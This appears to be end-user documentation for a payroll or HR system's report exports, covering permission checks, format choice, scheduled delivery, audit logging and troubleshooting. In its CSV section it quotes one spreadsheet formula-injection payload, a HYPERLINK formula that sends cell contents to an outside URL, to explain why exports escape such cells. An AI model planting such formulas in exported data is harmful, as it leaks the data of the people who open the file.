# Reports and exports

For the people who run them, and for whoever has to answer "who took a copy of
that".

---

## 1. What happens when you export

1. Your permission for that report in that company is checked **before any row
   is read**.
2. The report runs under **your own** row level security. The file contains what
   you could see, not what the report could see.
3. The file is written to a private bucket under a random path.
4. The export is recorded — who, what, how many rows, which data category, how
   many bytes, when it expires.
5. Only then do you get a link, and it lasts **one minute**.

Two consequences worth knowing.

**Your export and a colleague's export of the same report will differ**, and
neither is wrong. The PDF says who it was produced for on every page for this
reason: a printed report is not a statement of the organisation's position, it
is a statement of what one person could see.

**The file is deleted after a day.** Not hidden — the bytes are removed. This is
deliberate: an export is a snapshot of what you could read on the morning you
asked, and left in place it becomes a copy of last quarter's salaries that
outlives your access to them.

---

## 2. Choosing a format

| | Use for | Watch out for |
|---|---|---|
| **CSV** | Loading into another system | Everything is text. Leading zeros and long identifiers may be mangled by whatever opens it. |
| **Excel** | Anything a person will read or calculate with | Numbers stay numbers, dates stay dates, and employee numbers stay text so `0012345` survives. Carries a second sheet with the report's definition. |
| **PDF** | Printing, signing, filing | Paginated and branded, with the recipient and page numbers on every page. |
| **Print** | Reading on paper now | Opens a printable page with no navigation. Not row-capped — a truncated print with nothing saying so is how a partial list gets treated as complete. |

Prefer Excel where the numbers matter. CSV loses type information and that is
where reconciliations go wrong.

### A note on CSV and spreadsheets

A cell beginning `=`, `+`, `-`, `@`, tab or carriage return is treated as a
*formula* by Excel, LibreOffice and Google Sheets. Somebody who sets their own
address to `=HYPERLINK("https://…"&A1,"Click")` has planted something that runs
in your spreadsheet when you export.

Exports here neutralise those cells with a leading apostrophe — **except**
genuine numbers. A deduction of `-450.00` stays a number, because escaping every
leading minus would turn every deduction into text and your SUM would silently
come out wrong.

Excel files need no such escaping: a string cell is not evaluated.

---

## 3. Large exports

Above roughly 2,000 rows the file is built in the background instead of while
you wait, and you get a notification when it is ready. Above 250,000 rows the
export is refused — the answer there is a filtered report, not a bigger file.

Find them under **Reports → Your exports**. That page shows your own exports and
nobody else's, including for administrators: a job row carries the report code
and its parameters, and for something like a disciplinary report that is
disclosive before any file is opened.

---

## 4. Scheduled reports

A schedule renders **one file per recipient**, never one shared. Two people
subscribed to the same report legitimately see different rows, and a single
rendering sent to both would show one of them the other's scope.

Each recipient's permission is re-checked **at send time, not when the schedule
was created**. Somebody who has changed role since March stops receiving it in
June, and the skip is recorded with the reason rather than the schedule quietly
continuing or quietly dying.

Retries are idempotent on (schedule, date, format, recipient), so a partial
failure re-sends only what did not arrive.

---

## 5. For whoever has to answer the audit question

`report_exports` is append-only and records every export — interactive,
background and scheduled — with the exporter, report, row count, data category,
byte size, storage path and expiry. It cannot be edited, including by the
service role.

A download is recorded separately from a production, so the log distinguishes
*an export was produced* from *an export was taken*.

Skipped scheduled deliveries appear too, with the reason, so a schedule that
silently stopped reaching somebody is visible rather than absent.

---

## 6. Troubleshooting

| Symptom | Cause |
|---|---|
| "That export has expired" | Files are deleted after a day. Run it again. |
| The link stopped working | Links last a minute. Use **Download** again from Your exports. |
| The export queued instead of downloading | Over 2,000 rows. Watch for the notification. |
| It says too many rows | Over 250,000. Narrow it with a date range or a company. |
| Excel shows `#######` | Column width, not data. |
| A number came through as text | Check whether the column is an identifier — employee numbers and account numbers are text on purpose. |
| The report is empty | You may genuinely have no rows in scope. Ask somebody with wider permission to run it before assuming a fault. |
| The headcount report is slow | Known. It joins per employee and is over budget above about a thousand — see `LOAD_TEST_RESULTS.md`. Run it as a background export. |
